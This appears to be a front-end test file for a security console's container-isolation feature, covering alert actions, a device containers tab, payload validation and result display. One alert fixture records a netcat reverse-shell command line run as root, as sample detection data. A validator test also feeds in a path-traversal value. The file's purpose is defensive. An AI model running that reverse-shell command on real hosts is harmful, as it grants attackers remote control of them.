import { render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { describe, expect, it, vi } from 'vitest';
import type { AlertContext, ContainerIsolationSummary, DeviceContainer, DeviceContainers } from '../../api/types';
import { alertFixture, deviceFixture } from '../../test/fixtures';
import { installFetch, json, sessionRoutes, type Route } from '../../test/mockFetch';
import { renderApp } from '../../test/render';
import { reasonRequired } from '../../lib/actionReason';
import { buildContainerIsolation, buildContainerRelease, containerIdError } from '../../lib/containerIsolation';
import { actionSupported } from '../../lib/deviceOs';
import { actionLabel } from '../../lib/labels';
import { ContainerIsolationResult, isContainerData } from '../actions/ActionResultView';
import { buildPayload } from './ActionLauncher';

const CID = '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef';
const SUPPORTED: ContainerIsolationSummary = { capability: true, supported: true, reason: null, isolated_count: 0 };

function container(overrides: Partial<DeviceContainer> = {}): DeviceContainer {
  return {
    container_id: CID,
    short_id: CID.slice(0, 12),
    name: 'api',
    image: 'registry.example/api:2.1',
    runtime: null,
    pod: 'api-7f9c',
    namespace: 'prod',
    first_seen: '2026-11-22T10:00:00Z',
    last_seen: '2026-11-22T12:00:00Z',
    running: true,
    state: 'not_isolated',
    isolation: null,
    ...overrides,
  };
}

function listing(items: DeviceContainer[], summary = SUPPORTED, isolated = 0): DeviceContainers {
  return {
    items,
    window_days: 7,
    truncated: false,
    datalake_available: true,
    isolated_count: isolated,
    container_isolation: { ...summary, isolated_count: isolated },
  };
}

function ctxWithContainer(): AlertContext {
  return {
    source: 'engine',
    process: { guid: '', pid: 300, ppid: 200, exe: '/usr/bin/nc', cmdline: 'nc -e /bin/sh 10.9.9.9 4444', start: null, sha256: '' },
    parent: { guid: '', pid: 200, exe: '/bin/sh', cmdline: 'sh', user: 'root' },
    lineage: [],
    user: { uid: '0', user: 'root', euid: '', euser: '', gid: '', loginuid: '', login_user: '', session_id: '', tty: '' },
    target: { kind: '', path: '', address: '', port: '' },
    container: { id: CID, image: 'registry.example/api:2.1', name: 'api', pod: 'api-7f9c', namespace: 'prod' },
  } as unknown as AlertContext;
}

function alertRoutes(role: 'responder' | 'analyst', containers: DeviceContainers): Route[] {
  return [
    ...sessionRoutes(role),
    [
      'GET',
      '/api/alerts/a20',
      () => json(200, { ...alertFixture(20, { title: 'Reverse shell no contêiner' }), notes: [], history: [], raw: {}, context: ctxWithContainer() }),
    ],
    ['GET', '/api/devices/d1/containers', () => json(200, containers)],
    ['POST', '/api/devices/d1/actions', (call) => json(201, { id: 'act-1', state: 'queued', kind: 'ContainerIsolation', payload: (call.body as { payload: unknown }).payload })],
  ];
}

describe('Isolamento de contêiner: card "Ativos afetados" do alerta', () => {
  it('a responder isolates the detection container with a reason prefilled, the warning and the optional deadline', async () => {
    const user = userEvent.setup();
    const mock = installFetch(alertRoutes('responder', listing([container()])));
    renderApp('/alerts/a20');
    const assets = await screen.findByRole('region', { name: 'Ativos afetados' });
    await user.click(await within(assets).findByRole('button', { name: 'Isolar contêiner' }));
    const dialog = await screen.findByRole('dialog', { name: 'Isolar o contêiner api?' });
    expect(dialog).toHaveTextContent('O contêiner perde a rede (exceto loopback e as exceções). O host e os outros contêineres não são afetados.');
    expect(dialog).toHaveTextContent('a réplica nova não herda o isolamento');
    expect(dialog).toHaveTextContent('O estado só muda depois que o agente confirmar');
    const reason = within(dialog).getByLabelText(/Motivo/) as HTMLTextAreaElement;
    expect(reason.value).toBe('Detecção: Reverse shell no contêiner');
    await user.selectOptions(within(dialog).getByLabelText(/Duração do isolamento/), '3600');
    await user.type(within(dialog).getByLabelText(/Exceções de rede/), '10.20.0.0/16');
    await user.click(within(dialog).getByRole('button', { name: 'Isolar' }));
    await vi.waitFor(() => expect(mock.to('POST', '/api/devices/d1/actions')).toHaveLength(1));
    expect(mock.to('POST', '/api/devices/d1/actions')[0].body).toEqual({
      app_id: 'ISOLATION',
      kind: 'ContainerIsolation',
      payload: { containerId: CID, enabled: true, exclusions: ['10.20.0.0/16'], durationSeconds: 3600 },
      reason: 'Detecção: Reverse shell no contêiner',
    });
  });

  it('an exception wider than the rule is refused before sending', async () => {
    const user = userEvent.setup();
    const mock = installFetch(alertRoutes('responder', listing([container()])));
    renderApp('/alerts/a20');
    const assets = await screen.findByRole('region', { name: 'Ativos afetados' });
    await user.click(await within(assets).findByRole('button', { name: 'Isolar contêiner' }));
    const dialog = await screen.findByRole('dialog');
    await user.type(within(dialog).getByLabelText(/Exceções de rede/), '10.0.0.0/8');
    await user.click(within(dialog).getByRole('button', { name: 'Isolar' }));
    expect(await within(dialog).findByRole('alert')).toHaveTextContent('Exceção ampla demais (mínimo /16 no IPv4)');
    expect(mock.to('POST', '/api/devices/d1/actions')).toHaveLength(0);
  });

  it('an isolated container offers the release; pending waits for the agent; an analyst sees no button', async () => {
    const isolated = container({
      state: 'isolated',
      isolation: {
        container_id: CID, state: 'isolated', source: 'policy', rule: 'LNX-REVSHELL-01', exclusions: [], persistence: 'pinned',
        expires_at: '2026-11-23T12:00:00Z',
      },
    });
    installFetch(alertRoutes('responder', listing([isolated], SUPPORTED, 1)));
    const first = renderApp('/alerts/a20');
    let assets = await screen.findByRole('region', { name: 'Ativos afetados' });
    expect(await within(assets).findByRole('button', { name: 'Liberar contêiner' })).toBeInTheDocument();
    expect(within(assets).getByText('Isolado')).toBeInTheDocument();
    expect(within(assets).getByText('política')).toBeInTheDocument();
    expect(within(assets).getByText('fixado no kernel (sobrevive ao reinício do agente)')).toBeInTheDocument();
    first.unmount();

    installFetch(alertRoutes('responder', listing([container({ state: 'isolation_pending' })])));
    const second = renderApp('/alerts/a20');
    assets = await screen.findByRole('region', { name: 'Ativos afetados' });
    expect(await within(assets).findByText('Aguardando a confirmação do agente.')).toBeInTheDocument();
    expect(within(assets).queryByRole('button', { name: /contêiner/ })).toBeNull();
    second.unmount();

    const mock = installFetch(alertRoutes('analyst', listing([container()])));
    renderApp('/alerts/a20');
    assets = await screen.findByRole('region', { name: 'Ativos afetados' });
    expect(within(assets).getByText('api')).toBeInTheDocument();
    expect(within(assets).queryByRole('button', { name: 'Isolar contêiner' })).toBeNull();
    expect(mock.to('GET', '/api/devices/d1/containers')).toHaveLength(0);
  });

  it('an agent without the capability is not offered the action', async () => {
    installFetch(alertRoutes('responder', listing([container()], { capability: false, supported: false, reason: null, isolated_count: 0 })));
    renderApp('/alerts/a20');
    const assets = await screen.findByRole('region', { name: 'Ativos afetados' });
    await screen.findByText('api');
    await new Promise((r) => setTimeout(r, 20));
    expect(within(assets).queryByRole('button', { name: 'Isolar contêiner' })).toBeNull();
  });
});

function deviceRoutes(containers: () => DeviceContainers, device = deviceFixture({ container_isolation: { ...SUPPORTED, isolated_count: 1 } })): Route[] {
  return [
    ...sessionRoutes('responder'),
    ['GET', '/api/devices/d1', () => json(200, device)],
    ['GET', '/api/devices/d1/containers', () => json(200, containers())],
    ['GET', '/api/devices/d1/policy', () => json(200, { effective: {}, announced_kinds: '', desired: null, applied: null, in_sync: true })],
    ['GET', '/api/actions', () => json(200, { items: [], total: 0 })],
  ];
}

describe('Dispositivo: aba Contêineres', () => {
  it('lists the containers with the isolation state, the banner, the filters and the row actions', async () => {
    const user = userEvent.setup();
    const isolated = container({
      state: 'isolated',
      runtime: 'docker',
      isolation: {
        container_id: CID, state: 'isolated', source: 'console', exclusions: ['10.20.0.0/16'], persistence: 'memory',
        dropped_egress: 12, dropped_ingress: 3, last_action_id: 'act-9', runtime: 'docker',
      },
    });
    const stopped = container({ container_id: 'fe'.repeat(32), short_id: 'fe'.repeat(6), name: 'worker', image: 'worker:1', pod: null, namespace: null, running: false });
    const mock = installFetch(deviceRoutes(() => listing([isolated, stopped], SUPPORTED, 1)));
    renderApp('/devices/d1?tab=containers');
    expect(await screen.findByRole('tab', { name: /Contêineres/ })).toHaveAttribute('aria-selected', 'true');
    expect(await screen.findByText('1 contêiner isolado neste host.')).toBeInTheDocument();
    const table = await screen.findByRole('table', { name: 'Contêineres do dispositivo' });
    const rows = within(table).getAllByRole('row').slice(1);
    expect(rows).toHaveLength(2);
    expect(rows[0]).toHaveTextContent('api');
    expect(rows[0]).toHaveTextContent('prod/api-7f9c');
    expect(rows[0]).toHaveTextContent('em memória (reaplicado no reinício)');
    expect(rows[0]).toHaveTextContent('12 saída · 3 entrada');
    expect(within(rows[0]).getByRole('link', { name: 'Ver a ação' })).toHaveAttribute('href', expect.stringContaining('act-9'));
    expect(within(rows[0]).getByRole('button', { name: 'Liberar contêiner' })).toBeInTheDocument();
    expect(rows[1]).toHaveTextContent('parado');
    expect(within(rows[1]).getByRole('button', { name: 'Isolar contêiner' })).toBeInTheDocument();

    await user.click(screen.getByLabelText('Só isolados'));
    await vi.waitFor(() => expect(mock.to('GET', '/api/devices/d1/containers').at(-1)!.query.get('state')).toBe('isolated'));
    await user.click(screen.getByLabelText('Só em execução'));
    await vi.waitFor(() => expect(mock.to('GET', '/api/devices/d1/containers').at(-1)!.query.get('running')).toBe('true'));
  });

  it('shows the tab only on hosts that run containers', async () => {
    installFetch(deviceRoutes(() => listing([]), deviceFixture({ container_isolation: { ...SUPPORTED, container_host: false } })));
    const plain = renderApp('/devices/d1');
    expect(await screen.findByRole('tab', { name: /Visão geral/ })).toBeInTheDocument();
    expect(screen.queryByRole('tab', { name: /Contêineres/ })).toBeNull();
    plain.unmount();

    installFetch(deviceRoutes(() => listing([]), deviceFixture({ container_isolation: { ...SUPPORTED, container_host: true } })));
    renderApp('/devices/d1');
    expect(await screen.findByRole('tab', { name: /Contêineres/ })).toBeInTheDocument();
  });

  it('explains an empty host, a host without cgroup v2 and an older agent', async () => {
    installFetch(deviceRoutes(() => listing([])));
    const first = renderApp('/devices/d1?tab=containers');
    expect(await screen.findByText(/Nenhum contêiner visto neste host nos últimos 7 dias/)).toBeInTheDocument();
    first.unmount();

    installFetch(deviceRoutes(() => listing([container()], { capability: true, supported: false, reason: 'cgroup v1', isolated_count: 0 })));
    const second = renderApp('/devices/d1?tab=containers');
    expect(await screen.findByText(/O host não atende o isolamento de contêiner \(cgroup v1\)/)).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'Isolar contêiner' })).toBeNull();
    second.unmount();

    installFetch(deviceRoutes(() => listing([container()], { capability: false, supported: false, reason: null, isolated_count: 0 })));
    renderApp('/devices/d1?tab=containers');
    expect(await screen.findByText(/não anuncia o isolamento de contêiner/)).toBeInTheDocument();
  });

  it('shows an isolation not enforced now, a stopped container waiting to come back, and a locked registry', async () => {
    const reapplying = container({
      state: 'isolated',
      isolation: { container_id: CID, state: 'isolated', source: 'console', exclusions: [], enforced: false },
    });
    const waiting = container({
      container_id: 'fe'.repeat(32),
      short_id: 'fe'.repeat(6),
      name: 'worker',
      running: false,
      state: 'isolated',
      isolation: {
        container_id: 'fe'.repeat(32), state: 'isolated', source: 'policy', exclusions: [], enforced: true,
        waiting_since: '2026-11-22T12:05:00Z',
      },
    });
    installFetch(deviceRoutes(() => listing([reapplying, waiting], SUPPORTED, 2)));
    const first = renderApp('/devices/d1?tab=containers');
    const table = await screen.findByRole('table', { name: 'Contêineres do dispositivo' });
    const rows = within(table).getAllByRole('row').slice(1);
    expect(within(rows[0]).getByText('Isolamento não aplicado agora (reaplicando)')).toBeInTheDocument();
    expect(rows[1]).toHaveTextContent('Contêiner parado; o isolamento volta se ele reiniciar');
    expect(rows[1]).not.toHaveTextContent('reaplicando');
    first.unmount();

    const locked = { capability: true, supported: true, locked: true, reason: 'registro ilegível: estado.json', isolated_count: 1 };
    installFetch(
      deviceRoutes(() => listing([reapplying], locked, 1), deviceFixture({ container_isolation: locked })),
    );
    renderApp('/devices/d1?tab=containers');
    const alert = await screen.findByRole('alert');
    expect(alert).toHaveTextContent('O registro do isolamento de contêineres neste host está ilegível (registro ilegível: estado.json)');
    expect(screen.getByText('registro de contêineres ilegível')).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: /contêiner/ })).toBeNull();
  });

  it('the tab exists on Linux only', async () => {
    installFetch(deviceRoutes(() => listing([]), deviceFixture({ os: 'windows', os_name: 'Windows Server 2022' })));
    renderApp('/devices/d1');
    await screen.findByRole('heading', { name: 'web-01' });
    expect(screen.queryByRole('tab', { name: /Contêineres/ })).toBeNull();
  });
});

describe('Isolamento de contêiner: regras do console', () => {
  it('payloads follow the agent contract', () => {
    expect(containerIdError(CID.slice(0, 12))).toBeNull();
    expect(containerIdError('web-01')).toBeNull();
    expect(containerIdError('abc123')).toMatch(/curto/);
    expect(containerIdError('../etc')).not.toBeNull();
    expect(buildContainerIsolation(CID, '', '')).toEqual({ payload: { containerId: CID, enabled: true } });
    expect(buildContainerIsolation(CID, Array.from({ length: 65 }, (_, i) => `10.${i}.0.0/16`).join('\n'), '')).toEqual({ error: 'No máximo 64 exceções.' });
    expect(buildContainerRelease(CID)).toEqual({ payload: { containerId: CID, enabled: false } });
    expect(buildPayload('container-isolate', { containerId: CID, containerExclusions: '', isolationExpiry: '86400' } as never)).toEqual({
      payload: { containerId: CID, enabled: true, durationSeconds: 86400 },
    });
    expect(buildPayload('container-release', { containerId: ' web-01 ' } as never)).toEqual({ payload: { containerId: 'web-01', enabled: false } });
  });

  it('reason, labels and the menu gate', () => {
    expect(reasonRequired('ContainerIsolation')).toBe(true);
    expect(actionLabel('ISOLATION', 'ContainerIsolation', { enabled: true })).toBe('Isolar contêiner');
    expect(actionLabel('ISOLATION', 'ContainerIsolation', { enabled: false })).toBe('Liberar contêiner');
    const announced = { os: 'linux', status: { capabilities: { schema: '1', containerIsolation: 'true' } } };
    expect(actionSupported(announced, 'container-isolate')).toBe(true);
    expect(actionSupported({ os: 'linux', status: { capabilities: { schema: '1' } } }, 'container-isolate')).toBe(false);
    expect(
      actionSupported({ os: 'linux', status: { ...announced.status, containerIsolation: { schema: '1', supported: 'false' } } }, 'container-release'),
    ).toBe(false);
    expect(actionSupported({ os: 'windows', status: announced.status }, 'container-isolate')).toBe(false);
  });

  it('the action result shows the state, the persistence, the deadline and the exceptions', () => {
    const data = { containerId: CID, state: 'isolated', changed: true, runtime: 'docker', persistence: 'pinned', since: 1800000000, expiresAt: 1800003600, exclusions: 2 };
    expect(isContainerData(data)).toBe(true);
    expect(isContainerData({ rules: 3 })).toBe(false);
    render(<ContainerIsolationResult data={data as never} />);
    expect(screen.getByText('Isolado')).toBeInTheDocument();
    expect(screen.getByText('fixado no kernel (sobrevive ao reinício do agente)')).toBeInTheDocument();
    expect(screen.getByText('docker')).toBeInTheDocument();
    expect(screen.getByText('2')).toBeInTheDocument();
  });
});
